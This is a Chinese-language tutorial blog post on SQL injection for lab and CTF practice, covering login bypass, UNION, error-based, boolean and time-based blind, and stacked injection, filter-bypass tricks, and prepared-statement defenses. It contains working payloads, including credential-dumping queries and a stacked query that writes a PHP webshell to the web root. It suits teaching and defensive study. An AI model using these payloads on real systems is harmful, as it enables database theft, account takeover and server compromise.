---
title: "SQL注入入门基础"
date: 2026-12-13
draft: true
tags: ["SQL注入基础知识", "Web安全"]
categories: ["靶场"]
description: "SQL注入前置基础知识，SQL注入概念。"
---

> 从SQL注入原理讲到五种常见注入类型的完整利用链，对SQL注入建立一个印象，了解一下基础知识，为后面打靶场、做题打下基础。
>
> 本文只用于授权靶场、教学与自身安全建设，请勿对未授权目标使用。

---

## 1. 理解 SQL 注入

SQL 注入的本质就是：**数据与代码的边界被打破**，用户可控输入被拼接到sql语句中执行。

它的危害：

- 拖走整库（账号、密码、手机号、订单）；
- 绕过登录进后台；
- 读写服务器文件，进一步拿 webshell；
- 高权限时执行系统命令、横向内网。

---

## 2. 原理：三个条件同时成立才存在注入

| 条件 | 含义 | 反例（安全写法） |
| --- | --- | --- |
| 用户可控输入 | 表单、URL 参数、Cookie、HTTP 头等能被篡改 | 写死的常量 |
| 动态拼接 SQL | 用字符串拼接构造查询 | 参数化查询 |
| 无有效过滤/转义 | 引号、注释符、逻辑运算符能进语法层 | 预编译 + 白名单 |

三者缺一不可。只满足前两个、但输入被严格参数化，也打不进去。

### 2.1 例子一：登录框

```php
$username = $_POST['username'];
$password = $_POST['password'];
$sql = "SELECT * FROM users WHERE username = '$username' AND password = '$password'";
$result = mysqli_query($conn, $sql);
```

正常输入 `admin` / `123456`，拼出来是：

```sql
SELECT * FROM users WHERE username = 'admin' AND password = '123456'
```

攻击者用户名填 `admin' --`，密码随便：

```sql
SELECT * FROM users WHERE username = 'admin' -- ' AND password = 'xxx'
```

`--` 把后面的密码校验整段注释掉了，实际执行的是：

```sql
SELECT * FROM users WHERE username = 'admin'
```

只要 admin 存在，密码填什么都登录成功。

### 2.2 例子二：文章页

```php
$id = $_GET['id'];
$sql = "SELECT * FROM article WHERE id = $id";
```

正常 `?id=1`：

```sql
SELECT * FROM article WHERE id = 1
```

恶意 `?id=1 OR 1=1`：

```sql
SELECT * FROM article WHERE id = 1 OR 1=1
```

`OR` 只要一边为真，整个条件就为真。`WHERE` 永远成立 = 不做任何筛选 = 返回表里所有数据。

### 2.3 关键认知：注入点不是一个“输入框”

只要这个值最终进了 SQL，它就是潜在注入点：GET/POST 参数、Cookie、`User-Agent`、`Referer`、`X-Forwarded-For`、JSON 字段、排序/分页参数，都是潜在的注入点。

---

## 3. 先补一点数据库常识

SQL注入需要对数据库有一点概念，这里给出最小必要知识：

| 概念 | 说明 | 例子 |
| --- | --- | --- |
| 库（database） | 一个项目一个库 | `dvwa`、`security` |
| 表（table） | 库里的数据表 | `users` |
| 字段（column） | 表的列 | `id`、`username`、`password` |
| 记录（row） | 表里的一行数据 | 一个用户 |
| `information_schema` | MySQL 自带的“元数据库”，存所有库/表/字段的信息 | `tables`、`columns` |

`information_schema` 是注入里最重要的库，因为拖库顺序永远是：

```text
当前库 → 库里的表 → 表里的字段 → 字段里的数据
```

对应三张“地图”：

```sql
-- 所有库
select schema_name from information_schema.schemata;

-- 某个库的所有表
select table_name from information_schema.tables where table_schema='库名';

-- 某张表的所有字段
select column_name from information_schema.columns where table_name='表名';
```

---

## 4. 第一步：判断有没有注入

### 4.1 数字型

后端是 `WHERE id = $id`（变量外面没有引号）：

```text
?id=1          正常，观察正常页面
?id=1'         报错，输入进了 SQL 语法层
?id=1 and 1=1  正常，and 被当关键字执行了
?id=1 and 1=2  无数据，逻辑真的生效，注入坐实
```

判断要点：第三、四句必须**一个正常、一个异常**。如果都正常或都报错，说明逻辑没执行。

### 4.2 字符型：一个单引号就够

后端是 `WHERE username = '$username'`：

```text
?username=admin'
```

拼出来：

```sql
SELECT * FROM user WHERE username = 'admin''
```

两个引号不配对，语法报错。**能报错，说明单引号没被过滤、没被转义，直接进了语法层**——这就是字符型注入的入口。

为什么能打？因为：

1. 能闭合，说明能控制引号边界；
2. 能控制边界，就能提前结束原字符串；
3. 提前结束后，后面就能自己写 SQL 逻辑。

### 4.3 闭合符和注释符

闭合符不止单引号，常见有：

```text
'        "        ')        ")        '))
```

最省事的判定方法：输入一个反斜杠 `\`。反斜杠会把它后面的字符转义，报错里 `\'`、`\')`、`\"` 长什么样，闭合符就是什么。

闭合之后原语句还剩一截尾巴，必须注释掉：

| 注释符 | 说明 | 注意 |
| --- | --- | --- |
| `#` | MySQL 单行注释 | 放 URL 里要写 `%23`，否则浏览器当锚点不发送 |
| `-- ` | SQL 标准注释 | 横杠后必须有空格 |
| `--+` | 同上 | `+` 在 URL 里解码成空格，最常用 |
| `/* */` | 块注释 | 可跨行 |
| `/**/` | 空注释 | 可以当空格用 |

### 4.4 哪些地方最常出现

- 文章详情 `?id=`、商品详情 `?pid=`；
- 登录、注册、搜索框；
- 分页 `?page=`、排序 `?sort=`；
- 后台列表的筛选条件；
- Cookie 里的用户标识、`User-Agent` 入库统计。

---

## 5. 万能密码：直观的演示

登录 SQL 是 `WHERE username='$user' AND password='$pwd'` 时：

```sql
-- 方式一：注释掉密码
用户名：admin' --

-- 方式二：OR 永真，登进第一个用户
用户名：' or 1=1 --

-- 方式三：MySQL 的另一种注释
用户名：admin' #
```

三种都能绕过密码校验。**这也是“输入被当代码执行”最直观的例子。**

---

## 6. 五种常见注入类型

| 类型 | 前提 | 页面特征 | 速度 |
| --- | --- | --- | --- |
| 联合查询 UNION | 页面显示查询结果 | 有数据回显 | 最快，一次一串 |
| 报错注入 | 页面显示数据库报错 | 有 SQL 错误信息 | 快，一次约 32 字符 |
| 布尔盲注 | 页面有真假差异 | 只显示对/错 | 慢，逐字符 |
| 时间盲注 | 页面完全无差异 | 只能靠响应时间 | 最慢 |
| 堆叠注入 | 驱动允许多语句 | 视场景 | 可写文件、改数据 |

选择顺序：**先看有没有回显，再看有没有报错，都没有才做盲注。**

---

## 7. 联合查询注入：有回显时首选

### 7.1 猜列数

```sql
?id=1' order by 1 --+
?id=1' order by 2 --+
?id=1' order by 3 --+
...直到报错
```

`order by N` 是按第 N 列排序；没有第 N 列时 MySQL 报 `Unknown column 'N' in 'order clause'`。**报错前那个数字就是列数**。

### 7.2 让原查询查空

```sql
?id=-1' union select 1,2,3 --+
```

`-1` 让前半句查不到数据。否则原数据会先显示，注入的那行可能被挤掉。

### 7.3 找显位

页面出现哪个数字，那个位置就能输出数据。

### 7.4 库 → 表 → 字段 → 数据

```sql
-- 库名、当前用户、版本
?id=-1' union select 1,database(),version() --+

-- 表名
?id=-1' union select 1,group_concat(table_name),3
  from information_schema.tables where table_schema=database() --+

-- 字段名
?id=-1' union select 1,group_concat(column_name),3
  from information_schema.columns where table_name='users' --+

-- 数据
?id=-1' union select 1,group_concat(username,0x3a,password),3 from users --+
```

`0x3a` 是冒号 `:` 的十六进制，用来分隔两列。`group_concat()` 把多行合并成一行，一次拖完。

### 7.5 三个坑

1. **列数必须一致**：前后列数不同会报 `different number of columns`；
2. **`-1` 不能省**：省了显位可能看不到；
3. **`group_concat` 有长度上限**：默认 1024 字节，超了会被截断，长数据要 `substr` 分段或 `limit 0,1` 一条条取。

---

## 8. 报错注入

页面不显示数据，但会把数据库报错打出来，就让数据库“故意报错”，把数据拼进错误信息。

```sql
?id=1' and updatexml(1,concat(0x7e,database(),0x7e),1) --+
```

`updatexml(1, 路径, 1)` 本来用来改 XML，第二个参数传非法 XPath，MySQL 就报错并把内容带出来：

```text
XPATH syntax error: '~security~'
```

`~` 中间就是数据。等价的还有 `extractvalue(1,concat(0x7e,database()))`。

四个位置的模板：

```sql
-- 库
and updatexml(1,concat(0x7e,database()),1)

-- 表
and updatexml(1,concat(0x7e,(select group_concat(table_name)
  from information_schema.tables where table_schema=database())),1)

-- 字段
and updatexml(1,concat(0x7e,(select group_concat(column_name)
  from information_schema.columns where table_name='users')),1)

-- 数据
and updatexml(1,concat(0x7e,(select group_concat(username,0x3a,password)
  from users)),1)
```

> **32 字符截断**：报错回显只有 32 个字符左右，长数据必须 `substr` 分段，例如 `substr(password,1,20)`、`substr(password,21,20)`，而且每段故意重叠几个字符，方便校验拼接。

`updatexml` 被拦时，还可以换 `floor(rand(0)*2)` 主键冲突报错、`exp(~(...))` 溢出报错等。

---

## 9. 布尔盲注：只能问“是/不是”

页面既不显示数据也不显示报错，只显示两种状态（存在/不存在、成功/失败），就一个字符一个字符猜。

三件套：

| 函数              | 作用        | 例子                                  |
| --------------- | --------- | ----------------------------------- |
| `length(x)`     | 取长度       | `length(database())=4`              |
| `substr(x,n,1)` | 取第 n 个字符  | `substr(database(),1,1)='d'`        |
| `ascii(x)`      | 转 ASCII 码 | `ascii(substr(database(),1,1))=100` |

流程固定四层：

```text
库名长度 → 库名逐字符 → 表数量/表名长度 → 表名逐字符 → 字段 → 数据
```

payload 形式：

```sql
?id=1' and length(database())=4 --+               -- 页面正常 → 长度是 4
?id=1' and ascii(substr(database(),1,1))=100 --+  -- 页面正常 → 第 1 位是 'd'
?id=1' and (select count(table_name) from information_schema.tables
  where table_schema=database())=2 --+            -- 表数量
?id=1' and ascii(substr((select table_name from information_schema.tables
  where table_schema=database() limit 0,1),1,1))=117 --+  -- 第 1 张表首字母 'u'
```

**二分法**能把每个字符从最多 95 次压到 7 次：先问 `>100`，再问 `>110`……不断折半。

> 必须先确认“什么现象代表条件为真”，可能是页面出现某关键字、结果行数变化、HTTP 状态码不同等。

---

## 10. 时间盲注

页面完全一样，只能靠响应时间判断：

```sql
?id=1' and sleep(5) --+                          -- 确认延时生效
?id=1' and if(1=1,sleep(5),0) --+                -- 真：睡 5 秒
?id=1' and if(1=2,sleep(5),0) --+                -- 假：立刻返回
?id=1' and if(length(database())=4,sleep(5),0) --+
?id=1' and if(ascii(substr(database(),1,1))>100,sleep(5),0) --+
```

`if(条件, 成立执行, 不成立执行)`。把布尔盲注里所有判断条件塞进 `if` 的第一个参数即可。

注意事项：

- **先测基线**：正常请求耗时测 3～5 次，阈值取 3～5 倍；
- **别用 5 秒**：`sleep(0.5)` 就够；
- **`sleep` 被拦**：换 `benchmark(10000000,md5(1))` 用 CPU 耗时代替；
- **网络抖动**：延时判断天然不可靠，重要字符多测一次。

---

## 11. 堆叠注入：用分号再起一句

```sql
?id=1'; show databases; --+
```

前提是驱动允许多语句执行（如 PHP 的 `mysqli_multi_query()`）。它的价值通常不在查数据（第二条语句结果一般不回显），而在：

```sql
-- 改数据
?id=1'; update users set password='hack' where username='admin'; --+

-- 写文件（需要 FILE 权限 + secure_file_priv 允许 + 目录可写）
?id=1'; select '<?php @eval($_POST[cmd]);?>' into outfile '/var/www/html/shell.php'; --+
```

> 堆叠能执行 `drop`、`delete`、`update`。**授权环境也要谨慎**：靶场可以重装，真实业务可能回滚不回来。

---

## 12. 绕过过滤：先探明拦了什么

| 被拦 | 绕法 | 示例 |
| --- | --- | --- |
| 空格 | 注释、特殊空白、括号 | `union/**/select`、`%09`、`%0a` |
| 关键字（替换为空） | 双写 | `select` → `seselectlect` |
| 关键字（正则命中） | 大小写、注释分割 | `UnIoN SeLeCt`、`un/**/ion` |
| 引号 | 十六进制、`char()` | `'admin'` → `0x61646d696e` |
| `=` | 等价运算符 | `like`、`regexp`、`between`、`in` |
| `and` / `or` | 逻辑符 | `&&`、`\|\|` |
| `substr` | 等价函数 | `mid`、`substring`、`left` |
| `sleep` | 等价函数 | `benchmark()` |
| `information_schema` | 替代表 | `sys.schema_table_statistics` |

MySQL 的内联注释是绕过滤利器：

```sql
/*!union*/ /*!select*/ 1,2,3
/*!50000select*/        -- 5.00.00 以上版本才执行
```

安全设备把它当注释，数据库却会执行。

---

## 13. 防御：把边界重新画出来

### 13.1 预编译是唯一正解

```php
// 错误：拼接
$sql = "SELECT * FROM users WHERE id = " . $_GET['id'];

// 正确：预处理 + 绑定，输入永远只是值
$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ?');
$stmt->execute([$_GET['id']]);
```

`mysqli_real_escape_string` 不是正解：它只对“被引号包裹的字符型”有效。数字型没引号时，转义等于没做。

### 13.2 标识符只能白名单

表名、列名、排序方向不能参数化，必须用白名单：

```php
$allowed = ['id', 'username', 'created_at'];
$order = in_array($_GET['sort'], $allowed, true) ? $_GET['sort'] : 'id';
```

### 13.3 其他防线

- **类型强转**：`$id = (int)$_GET['id'];`
- **最小权限**：Web 账号只给业务需要的表权限，不给 `FILE`、`DROP`、跨库读；
- **关闭报错回显**：`display_errors = Off`，错误进日志；
- **WAF / RASP**：只能当补丁，不能替代预编译；
- **日志监控**：`union`、`information_schema`、`sleep(`、`extractvalue(` 都是明显特征。

---

## 14. 速查表

```text
有回显        → union select（order by 猜列 → -1 让位 → 库表字段数据）
有报错        → updatexml / extractvalue（32 字符，substr 分段）
真假有差异    → 布尔盲注（length + ascii(substr)，二分）
完全无差异    → 时间盲注（if + sleep，先测基线）
能多语句      → 堆叠（; 分隔，写文件/改数据）

常用函数：database() version() user() @@datadir
          group_concat() substr() ascii() length() sleep() if()
```
